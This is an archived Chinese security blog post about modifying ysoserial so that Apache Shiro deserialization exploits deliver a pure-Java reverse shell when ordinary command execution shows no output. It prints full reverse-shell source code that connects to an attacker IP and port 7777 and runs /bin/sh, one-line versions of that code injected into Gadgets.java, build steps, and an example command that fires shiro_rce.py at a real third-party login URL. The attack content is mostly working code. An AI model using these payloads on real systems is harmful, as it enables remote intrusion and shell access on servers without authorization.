---
title: JAVA4-改写ysoserial解决常规shell失效问题
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2020/06/17/%E6%B5%8B%E8%AF%95/JAVA4-%E6%94%B9%E5%86%99ysoserial%E8%A7%A3%E5%86%B3%E5%B8%B8%E8%A7%84shell%E5%A4%B1%E6%95%88%E9%97%AE%E9%A2%98
published_at: '2020-06-17'
archived_at: '2027-01-01'
category: 01-web-security
tags: []
summary: 最近项目中碰到了两个shiro反序列化，能出网反弹shell失败的情况，和公司师傅请教了一下，豁然开朗，修改了一下ysoserial的一些源码，也成功打通了 改动的仓库<https://github.com/Kit4y/shuyu-ysoserial>
  打包版本<https://github.com/Kit4y/Awe...
license: 版权归原作者所有
content_hash: sha256:761180f7ed367c03d1447c0d019c0d06599671aee3c772fc6e4cc8ab33ae7727
---

> **原文标题**：JAVA4-改写ysoserial解决常规shell失效问题
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2020/06/17/%E6%B5%8B%E8%AF%95/JAVA4-%E6%94%B9%E5%86%99ysoserial%E8%A7%A3%E5%86%B3%E5%B8%B8%E8%A7%84shell%E5%A4%B1%E6%95%88%E9%97%AE%E9%A2%98>
> **发布日期**：2020-06-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

最近项目中碰到了两个shiro反序列化，能出网反弹shell失败的情况，和公司师傅请教了一下，豁然开朗，修改了一下ysoserial的一些源码，也成功打通了
改动的仓库<https://github.com/Kit4y/shuyu-ysoserial>
打包版本<https://github.com/Kit4y/Awesome_shiro/tree/master/shiro_shuyu>

## 为什么之前打不通？

两次项目均是这种情况，可以出网，可以反弹shell,但是命令执行就是没有回显

![](./images/01.webp)

在前文中，我们捋了一下yso项目的结构[JAVA3-ysoserial调试和构造URLDNS的pop链](/2020/05/29/java-dai-ma-shen-ji-ru-men-3-ysoserial-diao-shi-he-gou-zao-urldns-de-pop-lian/),再看一下yso的项目框架

```java
│  GeneratePayload.java {{生成poc的入口函数}}
│  Deserializer.java {{反序列化模块}}
│  Serializer.java {{序列化模块}}
│  Strings.java {{字符处理模块}}
│
├─exploit {{一些直接调用的exp}}
│      JBoss.java
│      JenkinsCLI.java
│      JenkinsListener.java
│      ......
│
├─payloads {{生成gadget poc的代码}}
│  │  CommonsBeanutils1.java
│  │  URLDNS.java
│  │  .....
│  │
│  ├─annotation {{一些不重要的配置}}
│  │      Authors.java
│  │
│  └─util  {{一些重复使用的单元}}
│          ClassFiles.java
│          Gadgets.java
│
└─secmgr {{和安全有关的管理}}
        DelegateSecurityManager.java
        ExecCheckingSecurityManager.java
```

通过点追踪，我们找命令执行的拼接片段在ysoserial\payloads\util\ Gadgets.java

![](./images/02.webp)

命令是通过

```java
String cmd="java.lang.Runtime.getRuntime().exec(\"" +
            command.replaceAll("\\\\","\\\\\\\\").replaceAll("\"", "\\\"") + "\");";
```

也就是<https://github.com/Kit4y/shuyu-ysoserial/blob/master/src/main/java/ysoserial/payloads/util/Gadgets.java>这里的120行左右
拼接，然后作者在代码上注释了一行有意思的话

> // TODO: could also do fun things like injecting a pure-java rev/bind-shell to bypass naive protections

很明白了，我们可以改成自己的纯java的片段，简直为所欲为，所以我们也打算对他下手了。

## java原生Socket_shell

这个不多说网上都有,这里为了反序列化，将所有的函数写上完整的包路径，比如java.net.Socket,java.io.IOException

```java
public class rce {
    public static void main(String[] args) throws java.io.IOException, InterruptedException {
        String host="XXX.XXX.XXX.XXX";
        int port=7777;
        String cmd="/bin/sh";
        Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
        java.net.Socket s=new java.net.Socket(host,port);
        java.io.InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();
        java.io.OutputStream po=p.getOutputStream(),so=s.getOutputStream();
        while(!s.isClosed()) {
            while(pi.available()>0) {
                so.write(pi.read());
            }
            while(pe.available()>0) {
                so.write(pe.read());
            }
            while(si.available()>0) {
                po.write(si.read());
            }
            so.flush();
            po.flush();
            Thread.sleep(50);
            try {
                p.exitValue();
                break;
            }
            catch (Exception e){
            }
        };
        p.destroy();
        s.close();
    }
}
```

可以编译运行一下测试

![](./images/03.webp)

## 植入代码问题(如果只看结果可以跳过这一段)

因为这是java,理论上直接讲我们socket的shell换行符删除，应该就能直接运行
于是将cmd改成暂时写死的的反弹shell代码片

```
cmd=" String host=\"XXX.XXX.XXX.XXX\";int port=7777;String cmd=\"/bin/sh\";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();java.net.Socket s=new java.net.Socket(host,port);java.io.InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();java.io.OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()) {while(pi.available()>0) {so.write(pi.read());}while(pe.available()>0) {so.write(pe.read());}while(si.available()>0) {po.write(si.read());}so.flush();po.flush();try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();"
```

果不其然直接报错

![](./images/04.webp)

看了很久这个报错，问了一下师傅（Orz长亭师傅是真的顶
原因在ProcessBuilder的构造
报错说`[source error] cannot find constructor java.lang.ProcessBuilder(java.lang.String)`意味着字符串当参数就不能反序列化了，我们查看ProcessBuilder源码

```java
/**
    * Constructs a process builder with the specified operating
    * system program and arguments.  This is a convenience
    * constructor that sets the process builder's command to a string
    * list containing the same strings as the {@code command}
    * array, in the same order.  It is not checked whether
    * {@code command} corresponds to a valid operating system
    * command.
    *
    * @param command a string array containing the program and its arguments
    */
public ProcessBuilder(String... command) {
    this.command = new ArrayList<>(command.length);
    for (String arg : command)
        this.command.add(arg);
}
```

原来这里应该改成字符串数组，于是我们可以把 `String cmd="/bin/sh";`改成`String[] cmd=new String[]{\"/bin/sh\"}`(军先师傅tql,
还有一个是Thread.sleep(50);也报错了，我们先直接删除

然后重新mvn打包-生成ysoserial.jar打一下试试

```
jar ：mvn clean install -Dmaven.test.skip=true
war：mvn clean package -Dmaven.test.skip=true
```

ok-成功打通了！

![](./images/05.png)

## 优化

现在我们只要把ip和端口写活着即可,因为暂时不想改整体框架的内容，就直接将command改了一下-懒癌是这样的，随手一改

```java
 String[] cmds = command.split(" ");
String ip=cmds[0];
String port=cmds[1];
String cmd="String host=\""+ip+"\";int port="+port+";String[] cmd=new String[]{\"/bin/sh\"};Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();java.net.Socket s=new java.net.Socket(host,port);java.io.InputStream pi=p.getInputStream(),pe=p.getErrorStream(),si=s.getInputStream();java.io.OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()) {while(pi.available()>0) {so.write(pi.read());}while(pe.available()>0) {so.write(pe.read());}while(si.available()>0) {po.write(si.read());}so.flush();po.flush();try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();";
```

<https://github.com/Kit4y/Awesome_shiro/tree/master/shiro_shuyu>
尝试运行一下
`python3 shiro_rce.py http://www.baidu.com/login.do "xxx.xxx.xx.xx 7777"`

![](./images/06.webp)

## 感触

学习java项目，研究源码是最直接最深触的学习途径，比去什么垃圾教程上看好多了。不仅可以看到项目如何跑，还能膜一下大佬们怎么写优雅的代码。通过修改源码改成自己顺手的工具也是一个不错的学习过程。Orz长亭师傅tql
